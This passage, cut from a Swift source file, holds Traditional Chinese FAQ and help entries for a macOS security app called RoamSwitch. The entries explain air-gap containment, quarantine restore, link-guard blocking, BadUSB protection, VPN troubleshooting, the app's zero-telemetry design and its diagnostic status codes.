                title: "網路突然中斷（氣隙圍堵／保護等級）",
                summary: "可能是 RoamSwitch 的緊急氣隙或最大鎖定正在阻擋流量。如何找出原因並解除。",
                details: """
                • 檢查方式：查看是否有緊急視窗，並檢查通知歷史中是否有【緊急自動防護】、XProtect、ARP 詐騙或可疑指令執行等警示。Wi-Fi 無線電也可能已被關閉。
                • 解除方式：使用緊急視窗或通知中的解除按鈕。網路與 Wi-Fi 無線電會恢復。
                • 自動恢復：低可信度的觸發（如 ClickFix）即使沒有解除，輔助工具的保護機制也會在 10 分鐘內恢復網路。高可信度的觸發（勒索軟體誘餌檔案、XProtect 判定）不會自動放行：最長 1 小時後轉入降級模式，直到您從緊急視窗或通知解除。結束應用程式、當機或重新開機後亦同。
                • 剛開機後：開機閘最多可能在 90 秒內限制網路流量。
                • 其他原因：最大鎖定會封鎖連入連線，但不會阻止一般的連出使用，例如瀏覽網頁。也請檢查 VPN 終止開關（隧道中斷期間）、DNS 威脅防護的解析設定，以及連結保護的封鎖情況。
                """,
                recommendation: "圍堵啟動時，請先閱讀觸發的通知，確認安全後再解除。若某項防護經常誤觸發，可從選單個別關閉該項防護。"
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "還原誤判隔離的下載檔案",
                summary: "如何還原被誤判為威脅並隔離的自製指令碼或開發用執行檔，並將其排除於掃描之外。",
                details: """
                1. 開啟「惡意軟體防護」→「📦 管理隔離檔案…」。
                2. 在隔離的檔案清單中選取該檔案（會顯示原始路徑、威脅名稱與隔離時間）。
                3. 若確定為誤判，按下「排除並還原」：檔案會回到原始位置，並排除於未來的掃描之外。若只想還原一次，請按下「還原」。
                4. 若要取消排除，可在同一個視窗的「已從掃描中排除的路徑」清單中按下「取消排除」。
                5. 若要停止監控整個資料夾，請在網頁與郵件保護中調整「⚙️ 管理監控資料夾…」。
                """,
                recommendation: "若您無法確定某個檔案是否安全，請不要還原它，選擇「徹底刪除」即可。"
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "放置了 EICAR 測試檔卻沒有收到通知",
                summary: "這是設計上的行為。EICAR 測試特徵碼是無害的測試，因此不會顯示橫幅，也不會被隔離。此次偵測會被記錄於通知歷史中。",
                details: """
                • 確認方式：檢查「Mac 安全綜合診斷」→「🔔 通知歷史…」中是否有「偵測到 EICAR 測試簽章（無害）」的記錄。
                • 檔案狀態：維持原狀。
                • 若要測試真正的警示流程：可使用「惡意軟體防護」底部的模擬功能（「勒索軟體防禦模擬」、「惡意軟體偵測聯動 Air-Gap 模擬」、「Docker 風險偵測模擬」）。
                """,
                recommendation: "測試完成後請刪除 EICAR 檔案。"
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "我的開發伺服器或區域網路接收應用程式無法從其他裝置存取",
                summary: "未知監聽連接埠自動封鎖功能，可能封鎖了一個剛開始對外開放連接埠的程式。從 Mac 本機仍可正常存取。",
                details: """
                • 檢查方式：在通知歷史中尋找「已自動封鎖未知的監聽連接埠」。
                • 允許方式：使用通知中的「允許」按鈕，或從「外部公開連接埠」→ 該連接埠 → 連接埠稽核畫面允許。允許狀態會針對該執行檔永久生效。
                • 與手動隔離的差異：您自行以「執行外部隔離」隔離的連接埠，須在連接埠稽核畫面中以「解除隔離」還原。
                • 保護等級：在最大鎖定的網路上，防火牆會完全封鎖連入連線。若要允許區域網路存取，請將該網路註冊並設為平衡或信任。
                """,
                recommendation: "像 LocalSend 或 Syncthing 這類經常使用的區域網路接收應用程式，只要允許一次，之後就不會再被封鎖。"
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "連結保護誤封鎖合法網站／連線持續暫停中",
                summary: "當連結保護誤封鎖某網站，或以警告模式將其暫停時的處理方式。",
                details: """
                • 暫時允許：使用封鎖通知中的「本次允許（5 分鐘）」，或警告面板中的「允許」。兩者都只持續 5 分鐘。
                • 會被記住的選擇：只有警告面板中的「封鎖」會被記住。「允許」只持續 5 分鐘。
                • 暫停的連線自動被封鎖：警告模式若約 8 秒內沒有回應就會封鎖（故障關閉）。此結果不會被快取，因此重新載入頁面會再次詢問。
                • 看不到通知：橫幅式通知樣式可能會隱藏按鈕，因此也會顯示最前端面板。若在專注模式中，請檢查通知歷史。
                • 暫時停用：將模式切換為「關閉」。「先詢問（無回應則攔截）」仍會暫停符合的連線，因此無法停用此功能。
                """,
                recommendation: "若工作工具持續被封鎖，請先確認網域名稱是否有拼字錯誤或仿冒，再決定是否允許。"
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "我的外接鍵盤無法輸入（BadUSB 防護）",
                summary: "BadUSB 實體連接埠防護正在封鎖一個不在允許清單中的鍵盤，直到您核准為止。",
                details: """
                • 核准方式：在「⚠️ 偵測到未知 USB 裝置 / 鍵盤」視窗中點選「信任並允許」（可使用內建鍵盤或觸控式軌跡板操作）。
                • 找不到視窗：拔除並重新插入該裝置即可重新顯示。
                • 擴充座與 KVM 切換器：內建鍵盤功能的裝置也在涵蓋範圍內。若是您自己的裝置，請予以允許。
                • 輔助使用權限：當裝置無法被獨佔佔用時，所使用的替代封鎖方式依賴輔助使用權限。
                • 撤銷允許：可在「USB / BadUSB 防護設定…」中移除。
                """,
                recommendation: "若某裝置觸發了腳本輸入警告，請不要允許它，並將其拔除。"
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "VPN 隧道無法連線／流量無法通過",
                summary: "當 WireGuard 或 Tailscale 後端無法正常運作時的檢查事項。",
                details: """
                • WireGuard：確認已安裝 `brew install wireguard-tools`，並已匯入 `.conf` 檔。若狀態顯示「🟡 無回應（最後交握 …）」，請檢查 VPN 伺服器，以及設定檔中的金鑰與端點。由於終止開關為開啟狀態，隧道建立完成前不會有任何流量通過。
                • Tailscale：確認已安裝 CLI 並已登入（否則 VPN 選單會顯示原因和處理方法），並已選擇出口節點。若所選出口節點已離線，請改選其他節點。
                • App Store 版的 Tailscale：無法從應用程式外部設定出口節點，請在 Tailscale App 內選擇。
                • Tailscale 終止開關：在某些網路環境下可能會干擾 Tailscale 自身的連線；若無法連線，請將其關閉。
                • 在受信任網路上自動斷線是正常的行為。
                """,
                recommendation: "請先查看選單中的狀態列：WireGuard 看交握狀態，Tailscale 看出口節點狀態。"
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "日誌審計通知一直出現",
                summary: "同一種類的通知持續出現，是因為該種類的日誌持續出現。無法判斷種類的統計異常不會通知。",
                details: """
                • 同一種類持續出現時：通知中的「同類記錄過去的頻率」可看出與平常的差別。過去的頻率經 3 次檢查後學習完成。
                • 不會通知的內容：無法判斷種類的新模式與頻率暴增。可在通知歷史的「記錄稽核：無法分類的新模式：N」中查看。
                • 常見原因：sudo 或登入密碼輸錯、來自外部的 SSH 密碼嘗試、更新後 App 當機。
                • 想要停止時：請在選單中關閉「定期記錄稽核 (Pro)」（手動日誌審計仍可使用）。
                """,
                recommendation: "如果 SSH 登入失敗持續發生，且不需要遠端登入，請在「系統設定」>「一般」>「共享」中關閉它。"
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Zero Telemetry 隱私設計",
                summary: "RoamSwitch 及其 MCP 伺服器絕不會將稽核結果、網址、連接埠資訊、日誌或檔案內容傳送到外部伺服器。唯一的網路流量僅限以下明確列出的例外情況。",
                details: """
                • 完全在地執行：安全稽核、連接埠監控、連結分析、機密資訊稽核、日誌審計、病毒掃描與 MCP 通訊，全部都在裝置端完成。
                • 例外情況：
                  - 授權啟用與解除授權（僅在您操作時發生）以及開啟購買頁面
                  - 應用程式更新檢查（Sparkle）
                  - ClamAV 特徵庫更新（`freshclam`）
                  - 手動連結檢查（僅在點按時，向輸入的網址及其重新導向目標送出 HEAD 請求；檢查電子郵件地址時，還會查詢該網域的 MX、SPF 與 DMARC DNS 記錄；不會向分析 API 或開發者傳送任何內容）
                  - MCP 工具 `audit_url_safety`（僅在您於連結檢查視窗中開啟其網路檢查時，預設關閉）：對 AI 交來的連結，傳送與手動連結檢查相同的 HEAD 要求和 DNS 查詢，絕不送往內部位址
                  - 在「開啟連結前先檢查」（Pro，預設關閉）中點按短網址（22 個名稱）時，向短網址服務送出一次 HEAD（只讀取轉址目標，不連線到目標頁面，不記錄網址與目標，也不向開發者傳送任何內容）
                  - 下載連結保護的威脅情資、套件 CVE 對應表與漏洞 CVE 對應表（威脅情資每天、對應表約每週一次；僅接收、經簽署驗證、不傳送任何識別碼；連結保護的自動更新可以關閉）
                  - 與您所設定的 VPN 與安全 DNS 供應商之間的一般流量
                  - 實證型漏洞驗證針對 127.0.0.1（這台 Mac 本機）的非破壞性探測
                  - npm 簽章驗證（選擇性啟用，僅限 Pro）執行時會連線至 registry.npmjs.org
                • 程式碼中完全沒有任何遙測或使用情況蒐集。即使是輔助工具核准提醒功能，也只依賴裝置端的計數運作。
                • 對取得資料的檢查：威脅情報來源、CVE 對照表和 Web 規則，都會先驗證帶簽章的清單（manifest）再使用。產生日期早於 60 天、晚於 1 天之後的清單，以及比目前已安裝版本更舊的版本，都不使用。簽章金鑰可以透過清單進行更換和撤銷，已撤銷或已過期金鑰的簽章不予接受。特權輔助程式會用自己的記錄重新驗證連結保護的清單。這些檢查不進行任何通訊。
                """,
                recommendation: "即使在高機密的商業環境或個人開發環境中，也能安心使用而不必擔心資料外洩。"
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "診斷各項目的狀態(合格、需處理、無法確認、不適用)與分數的含義",
                summary: "安全診斷的每個項目是合格、需處理(不合格)、無法確認或不適用之一。無法確認和不適用的項目既不算合格也不算不合格,不計入分數。分數是在可判定的項目中合格項目所占的比例。",
                details: """
                • 合格表示達到標準,需處理表示未達到標準並附有改進建議。
                • 無法確認表示在這台 Mac 上無法做出可靠的判定,並非失敗。原因以與語言無關的代碼給出(get_security_report 的 `inconclusiveReason`,verify_security_findings 的 `reason`)。helper_unavailable:特權輔助程式未連線,無法讀取 sudoers 稽核這類需要 root 的項目。location_unavailable:讀取 Wi-Fi 需要位置資訊權限。gateway_unknown 和 no_baseline:ARP 檢查沒有預設閘道,或沒有可比較的受信任基準。tool_failed:檢查所用的指令失敗(例如開放連接埠清單)。not_verifiable:設定不是標準形式,無法斷定為啟用或停用(例如 SIP 的自訂設定)。not_measured:尚未測量。
                • 不適用表示該項目在目前情況下不適用(例如在受信任的網路上刻意關閉了保護)。
                • 分數 = 合格項目 ÷ 可判定項目(合格 + 需處理),再加上由設定預設切換的各項保護。無法讀取的項目不會反映在分數中,因此請先減少無法確認的項目,再看分數。
                """,
                recommendation: "請依原因代碼消除原因:連線特權輔助程式,為讀取 Wi-Fi 授予 RoamSwitch 位置資訊權限,然後重新整理診斷。使用 MCP 時,向 verify_security_findings 指定 checkIds,即可只重新評估這些項目。"
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "開啟連結前的檢查(切換預設網頁瀏覽器) (Pro)",
                summary: "在任何應用程式(郵件、PDF、聊天工具等)中點擊的連結，會在瀏覽器開啟之前，用完整的 URL(包括路徑和查詢)進行檢查。只有可疑的連結會先彈出確認視窗，其餘的直接交給原本的預設瀏覽器。預設關閉。",
                details: """
                • 開啟後，RoamSwitch 成為預設網頁瀏覽器(macOS 會請你確認)。會記住原本的瀏覽器，關閉後還原。
                • 判定與手動連結檢查器的分析相同(這台 Mac 的威脅清單、知名品牌的同形字偽裝、子網域偽裝、高風險頂級網域)。採用與連結保護相同的結論(允許、警告、攔截)，只有警告和攔截的連結才彈出確認視窗。預設回答是「不開啟」。
                • 沒有 Pro 時(例如授權已失效)，不做確認，所有連結都直接交給原本的瀏覽器。
                • 分析未發現問題的連結，也會與本機的路徑清單（釣魚網頁的完整網址）比對。比對只讀取本機檔案。
                • 對於短網址（22 個名稱），向短網址服務送出一次 HEAD 讀取轉址目標，並依目標頁面判定。若目標被標記，確認視窗的第一個理由會顯示其主機名稱。無法得知目標時（離線、服務不回傳轉址等），仍依以往判定短網址本身。
                • 不讀取郵件內文，也看不到應用程式在內建瀏覽器中開啟的連結。唯一的通訊是：遇到短網址時，向短網址服務送出一次 HEAD。不連線到目標頁面，不記錄網址與目標，也不向開發者傳送任何內容。其他連結不會產生任何通訊。
                """,
                recommendation: "透過「惡意軟體防護」選單中的「開啟連結前先檢查 (Pro)…」開啟或關閉。也可以在「系統設定」>「桌面與 Dock」中自行選擇預設網頁瀏覽器。預設組合不會自動切換此設定。"
            ),
        ]
    }
}
